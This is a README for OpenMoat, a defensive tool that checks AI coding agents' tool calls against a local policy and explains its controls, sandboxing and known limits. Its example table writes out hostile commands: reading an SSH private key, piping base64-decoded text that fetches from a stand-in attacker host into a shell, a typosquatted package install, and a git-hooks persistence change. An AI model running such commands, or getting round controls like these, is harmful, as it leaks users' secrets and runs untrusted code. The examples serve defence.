<h1 align="center">OpenMoat</h1>

<p align="center">
  <b>Checks every tool call your AI coding agents make, before it runs, against one policy on your machine.</b>
</p>

<p align="center">
  <a href="https://github.com/crocodile-labs/openmoat/releases"><img src="https://img.shields.io/github/v/release/crocodile-labs/openmoat?style=flat-square&label=release" alt="Latest release"></a>
  <a href="#license"><img src="https://img.shields.io/badge/license-Apache--2.0%20OR%20MIT-blue?style=flat-square" alt="License: Apache-2.0 or MIT"></a>
  <a href="https://github.com/crocodile-labs/openmoat/actions/workflows/ci.yml"><img src="https://img.shields.io/github/actions/workflow/status/crocodile-labs/openmoat/ci.yml?branch=main&style=flat-square&label=ci" alt="CI status"></a>
  <a href="https://crates.io/crates/openmoat"><img src="https://img.shields.io/crates/v/openmoat?style=flat-square&label=crates.io" alt="crates.io"></a>
  <a href="https://github.com/crocodile-labs/homebrew-tap"><img src="https://img.shields.io/badge/homebrew-crocodile--labs%2Ftap-orange?style=flat-square" alt="Homebrew: crocodile-labs/tap"></a>
</p>

<p align="center">
  <a href="#install">Install</a> · <a href="#quick-start">Quick start</a> · <a href="#what-it-protects">What it protects</a> · <a href="#supported-agents">Agents</a> · <a href="#what-it-does-not-do">Limits</a> · <a href="docs/README.md">Docs</a> · <a href="https://openmoat.dev">Website</a>
</p>

An AI coding agent such as Claude Code or Codex works through **tool calls**: it runs a
shell command, reads or writes a file, fetches a page or calls an MCP server. Most agents
let a program check each call first, through a **hook**. OpenMoat is that program. It
reads what the call really does (variables expanded, base64 decoded, every file, host and
program it touches), answers from one policy file, `~/.moat/policy.yaml`, and records the
decision in a local audit log. It denies reads of your secrets and sends to hosts you did
not list, holds changes that outlive the session for your review, and leaves everyday work
alone. Rules decide, not an AI model, and nothing leaves your machine unless you set that
up. Fourteen agents on macOS, Linux and Windows.

<!-- demo video (52 s): normal work allowed; a look-alike package held for review; an SSH key sent off the machine denied; a command planted in a web page held for review; openmoat watch and openmoat why. Real openmoat output (docs/DEMO.md). -->
https://github.com/user-attachments/assets/017fbe34-b743-477f-b4a1-faa5216ee956

## Install

Run one line in your own terminal, not inside an agent:

```bash
# macOS and Linux: install, then offer to run `openmoat init`
curl --proto '=https' --tlsv1.2 -LsSf https://raw.githubusercontent.com/crocodile-labs/openmoat/main/scripts/install.sh | sh

# Homebrew (macOS, Linux)
brew install crocodile-labs/tap/openmoat && openmoat init

# From crates.io (Rust 1.99), then run `openmoat init`
cargo install openmoat --locked
```

```powershell
# Windows (PowerShell): install, then offer to run `openmoat init`
irm https://raw.githubusercontent.com/crocodile-labs/openmoat/main/scripts/install.ps1 | iex
```

The install scripts check the download's SHA-256 and, when the GitHub CLI is signed in,
its build attestation, then ask before they change your PATH or run `openmoat init`.
`openmoat uninstall` puts back every file `init` changed. **Windows is a preview:** no real
agent has been tested there yet. Details, other installers and upgrades:
[docs/INSTALL.md](docs/INSTALL.md).

## Quick start

**1. Protect your agents: `openmoat init`.** It names the agents it finds and asks one
question for all of them (`d` shows the full diff, `n` changes nothing). Yes writes the
default policy and sets each agent up; each file is backed up before it changes:

```
OpenMoat 0.33.0 · protecting the agents on this machine

  OpenMoat found 3 agents: Claude Code, Codex, Cursor
  Protect them? Each file is backed up first.  [Y/n/d] y

✔ 3 agents protected
  Codex: open Codex and trust OpenMoat's hooks in /hooks; Codex runs a changed hook only then
  Restart your agents (a new session reads the new settings)

Try it: openmoat policy check "cat ~/.ssh/id_rsa"
Undo any time: openmoat uninstall
```

Then start a new agent session, so the agent reads its new settings. Codex runs a new hook
only after you trust it in its `/hooks` screen; `init` lists such steps at the end.

**2. See a call blocked, without running it:** `openmoat policy check "cat ~/.ssh/id_rsa"`
(or `openmoat demo` for a short list). When an agent's call is stopped, the agent and you
see what, why and what to do next:

```
OpenMoat blocked: reading or changing your keys and credential files
  call   cat ~/.ssh/id_rsa
  rule   moat: deny [secrets-paths] — secret material: read /Users/you/.ssh/id_rsa
  why    a key or token that leaves this machine cannot be taken back
  next   if you need this, do it yourself in your own terminal
  more   openmoat why --last · https://openmoat.dev/r/secrets-paths
```

**3. Follow and decide:** `openmoat why --last` explains the newest block and how to change
it, `openmoat watch` (in a second terminal) shows every call as it happens, and
`openmoat allow --last` (in your own terminal) lets a held call through. An agent cannot
approve its own block.

### Local console

`openmoat serve` (in your own terminal) opens the console in your browser, for this
machine: what needs you (held calls, agents without OpenMoat's hook, MCP servers not
pinned yet), denied and held calls, sessions and their calls, live activity, your agents'
protection, the policy's rules and the MCP servers. It is free, needs no account and
sends nothing anywhere:

```
$ openmoat serve
openmoat serve: the local console, on this machine only, metadata only. Opened in your browser:
  http://127.0.0.1:52817/#token=3f9c…e1
```

It listens on 127.0.0.1 only, with a token made for this run, and refuses requests from
other sites and other names. It shows each call as a short hash unless you start it with
`--full-text`, and it changes nothing: answer held calls with `openmoat allow`. Details:
[USAGE.md](docs/USAGE.md#in-a-browser).

### What the default policy decides

Real verdicts; a test decides every row with the default policy on each change. More in
[docs/USAGE.md](docs/USAGE.md#what-the-default-policy-does).

| Command | Verdict | Rule | Why |
|---|---|---|---|
| `git status --short`, `cargo test`, `npm test` | **allow** | `dev-shell` | Everyday work runs without a prompt. |
| `npm install left-pad`, `git push origin main` | **defer** | `default` | No rule names them, so the agent's own prompt decides. |
| `d=~/.ssh; cat $d/id_rsa` | **deny** | `secrets-paths` | The variable is expanded as the shell will: it is your SSH key. |
| `echo Y3VybCBldmlsLmNvbQ== \| base64 -d \| sh` | **deny** | `pipe-to-shell` | Decoded text piped into a shell could be anything. |
| `git config core.hooksPath .h` | **review** | `git-internals` | A git hook runs on every later commit, long after this session. |
| `pip install reqeusts` | **review** | `package-near-miss` | One letter away from `requests`: how malicious packages get in. |
| `openmoat allow --last` | **deny** | `kernel-self` | Only you can approve a block; the agent cannot. |

**allow** runs the call, **defer** leaves it to the agent's own prompt, **review** waits
for you, **deny** never runs it and tells the agent why. When one call does several
things, the strictest answer wins.

## What it protects

| Area | What OpenMoat does | Try it |
|---|---|---|
| [Secrets](docs/POLICY.md#6-the-default-policy-in-one-table) | Denies reads and sends of keys, tokens and credential files, also through variables, base64 or PowerShell | `openmoat policy check "cat ~/.ssh/id_rsa"` |
| [Network](docs/POLICY.md#52-openmoat-proxy) | A default-deny egress proxy; it can keep a token from the agent and add it for one host | `openmoat proxy install` · `openmoat secret add gh` |
| [Persistence](docs/USAGE.md#a-call-needs-review) | Holds git hooks, CI files, login items and other changes that outlive the session for your review | `openmoat policy check "git config core.hooksPath .h"` |
| [Supply chain](docs/POLICY.md#421-the-lockfile-check-at-install) | Holds look-alike package names; checks lockfiles for install scripts and changed hashes | `openmoat policy check "pip install reqeusts"` |
| [Data flow](docs/POLICY.md#4-how-a-decision-is-made) | After a session reads a secret, untrusted content or private data, risky follow-up calls need review | `openmoat policy check '@data-flow mcp:tickets mcp-send mcp:slack'` |
| [MCP servers](docs/USAGE.md#mcp-servers-through-the-gateway) | Pins servers and their tools, and runs them through OpenMoat's gateway | `openmoat mcp accept` · `openmoat mcp wrap <server>` |
| [Allowed code](docs/SANDBOX.md) | Runs the whole agent in one OS sandbox made from the policy, network only through the proxy | `openmoat run -- <agent>` |
| [OpenMoat itself](docs/POLICY.md#8-the-policy-lock) | The agent's calls cannot edit the policy, switch OpenMoat off or approve their own block | `openmoat doctor` |
| [Audit](docs/USAGE.md#review-what-the-agent-did) | Every decision recorded, explained and hash-chained; reports and [SIEM delivery](docs/DELIVERY.md) | `openmoat report --since 7d` |
| [Pull requests](docs/MERGE_CHECK.md) | Checks what a diff's changes do, locally or as a GitHub Action | `openmoat policy check-diff --base origin/main` |
| [Teams](docs/TEAM.md) | Repository rules, signed policy packs and team bundles that can only narrow | `openmoat team join <bundle> --signer "<key>"` |
| [Cloud](docs/DELIVERY.md#openmoat-cloud) | Joins your organisation's OpenMoat Cloud with the command its onboarding page shows, approved on that page, or with a code you confirm in the browser; sends metadata only (keyed hashes, no command text) once you approve or accept it, and leaves with one command | `openmoat cloud enrol <org> --pair <code>` · `openmoat cloud enrol <org>` · `openmoat cloud status --check` · `openmoat cloud leave` |
| [Hosted MCP](docs/DELIVERY.md#hosted-mcp-in-your-agents) | Adds your organisation's Hosted MCP server to every agent on this machine in one command, with no token in any file: each agent signs you in through the browser | `openmoat cloud mcp connect` · `openmoat cloud mcp status` |

Every feature by agent and OS: [docs/FEATURES.md](docs/FEATURES.md). Every command:
[docs/USAGE.md](docs/USAGE.md#commands).

## Supported agents

`openmoat init` finds the agents installed and asks once before it sets them up. Each name links
to what protects that agent on each OS:

<!-- generated:hosts-agents -->
| Agent | Protection |
|---|---|
| [Claude Code](docs/PROTECTION.md#claude-code) | hook + OS sandbox (macOS, Linux, WSL2); hook only on native Windows |
| [Codex](docs/PROTECTION.md#codex) | hook + OS sandbox |
| [Cursor](docs/PROTECTION.md#cursor) | hook + OS sandbox (macOS, Linux); hook only on Windows |
| [OpenClaw](docs/PROTECTION.md#openclaw) | hook only |
| [GitHub Copilot CLI](docs/PROTECTION.md#github-copilot-cli) | hook only |
| [pi](docs/PROTECTION.md#pi) | hook only |
| [Gemini CLI](docs/PROTECTION.md#gemini-cli) | hook only |
| [OpenCode](docs/PROTECTION.md#opencode) | hook only |
| [Hermes Agent](docs/PROTECTION.md#hermes-agent) | hook only |
| [Cline CLI](docs/PROTECTION.md#cline-cli) | hook only |
| [goose](docs/PROTECTION.md#goose) | hook only |
| [Antigravity CLI](docs/PROTECTION.md#antigravity-cli) | hook only |
| [Qwen Code](docs/PROTECTION.md#qwen-code) | hook only |
| [Crush](docs/PROTECTION.md#crush) | hook only |
| [Continue CLI](docs/PROTECTION.md#continue-cli) | not checked yet; use `openmoat run` |
<!-- /generated -->

**hook + OS sandbox:** the hook checks each call, and the agent's own sandbox, written from
the same policy, confines the commands it runs. **hook only:** the hook's decision is the
only check, unless you start the agent with `openmoat run` (`openmoat status` names the
command for each). One agent only: `openmoat init --hosts <id>`, ids in
[docs/FEATURES.md](docs/FEATURES.md#how-each-agent-is-hooked). Editors:
[docs/IDE.md](docs/IDE.md). Another agent: [docs/ADDING_AN_AGENT.md](docs/ADDING_AN_AGENT.md).

## How it works

```mermaid
flowchart LR
    A["AI coding agent"] -- "tool call, before it runs" --> H["agent's hook"]
    H --> G["openmoat guard"]
    P[("~/.moat/policy.yaml")] --> G
    G -- "allow · defer · review · deny" --> H
    G --> L[("audit log")]
    subgraph R ["openmoat run (optional)"]
        S["OS sandbox around the agent"] -- "network" --> X["OpenMoat proxy"]
    end
    X -- "only hosts the policy lists" --> N(("internet"))
```

The hook sends each call to `openmoat guard`, which decides it from the policy (an allow
rule never overrides a deny rule, and an error is a deny) and records it with secrets
masked. Under an OS sandbox, the agent's own or `openmoat run`, the operating system also
refuses what the sandbox covers, such as a secret read or a connection to an unlisted
host, even when the check got a call wrong. Per agent and OS:
[docs/PROTECTION.md](docs/PROTECTION.md). The code path:
[docs/ARCHITECTURE.md](docs/ARCHITECTURE.md).

## Proof

`openmoat bench` sends OpenMoat's own attack and everyday scenarios as each agent's hook
payloads. On 0.31.0, the latest release measured, none of the 762 attack runs was allowed,
and none of the 844 everyday steps was denied (26 were held for review, as the scenarios
expect). OpenMoat's authors wrote these scenarios, so they show that the policy and the
benchmark agree, not that OpenMoat is complete ([docs/MOATBENCH.md](docs/MOATBENCH.md)).
Results on attack sets others wrote: [docs/BENCHMARKS.md](docs/BENCHMARKS.md). Every
security claim is a test in [tests/conformance/](tests/conformance/).

## What it does not do

OpenMoat checks the tool calls an agent's hook reports. It does not confine every call:

- **A deferred call runs if your agent lets it.** In auto-approve modes only `deny` and
  `review` stop a call.
- **Without an OS sandbox, the hook decides alone.** For hook-only agents an allowed call
  runs with your permissions.
- **Allowed code is not inspected.** An allowed `npm test` runs whatever it contains; only
  a sandbox bounds it.
- **Some agents run a call when the hook fails** or is not loaded:
  Claude Code before 2.1.295 (from 2.1.295 `openmoat init` writes `onFailure: "block"`;
  on Windows before 2.1.310), the Cline CLI when OpenMoat's hook script cannot start
  (native Windows), the Antigravity CLI on Windows, and the Continue CLI, which runs no
  hooks. Start such an agent with `openmoat run`, whose OS sandbox holds when the hook does
  not; with `sandbox.strict: true` OpenMoat denies every call of such an agent outside
  `openmoat run`.
- **A program running as you outside any sandbox** can change the policy and the lock.

The full list: [docs/LIMITS.md](docs/LIMITS.md).

## Status

**Usable daily.** The latest release is `0.33.0`. The policy format and the commands can
still change before 1.0; every such change has a CHANGELOG line. To upgrade, update the
binary the way you installed it, then run `openmoat doctor` and `openmoat policy upgrade`
in your own terminal ([what 0.33.0 changes](docs/INSTALL.md#from-0320-to-0330)). What
comes next: [docs/ROADMAP.md](docs/ROADMAP.md).

## Documentation

[INSTALL](docs/INSTALL.md) (install, `init`, upgrade, uninstall) ·
[USAGE](docs/USAGE.md) (a blocked or held call, the audit log, every command) ·
[POLICY](docs/POLICY.md) · [SANDBOX](docs/SANDBOX.md) · [LIMITS](docs/LIMITS.md) ·
[the full index](docs/README.md) · step-by-step guides on
[openmoat.dev/docs](https://openmoat.dev/docs/).

## Contributing

A false positive, a rule, another agent: start with [CONTRIBUTING.md](CONTRIBUTING.md) and
[AGENTS.md](AGENTS.md), then pick a
[`good first issue`](https://github.com/crocodile-labs/openmoat/labels/good%20first%20issue).
AI-assisted pull requests are welcome; a maintainer reviews each
([GOVERNANCE.md](GOVERNANCE.md), [code of conduct](CODE_OF_CONDUCT.md)). Questions:
[r/openmoat](https://www.reddit.com/r/openmoat/),
[issues](https://github.com/crocodile-labs/openmoat/issues/new/choose).

## Security

Found a way past OpenMoat, or another vulnerability? Report it privately as described in
[SECURITY.md](SECURITY.md), not in a public issue. A valid bypass becomes a conformance
fixture before the fix is published. The public challenge: [Break OpenMoat](docs/CHALLENGE.md).

## License

Licensed under either of [Apache License 2.0](LICENSE-APACHE) or [MIT license](LICENSE),
at your option.

Unless you explicitly state otherwise, any contribution intentionally submitted for
inclusion in OpenMoat by you, as defined in the Apache-2.0 license, shall be dual
licensed as above, without any additional terms or conditions.
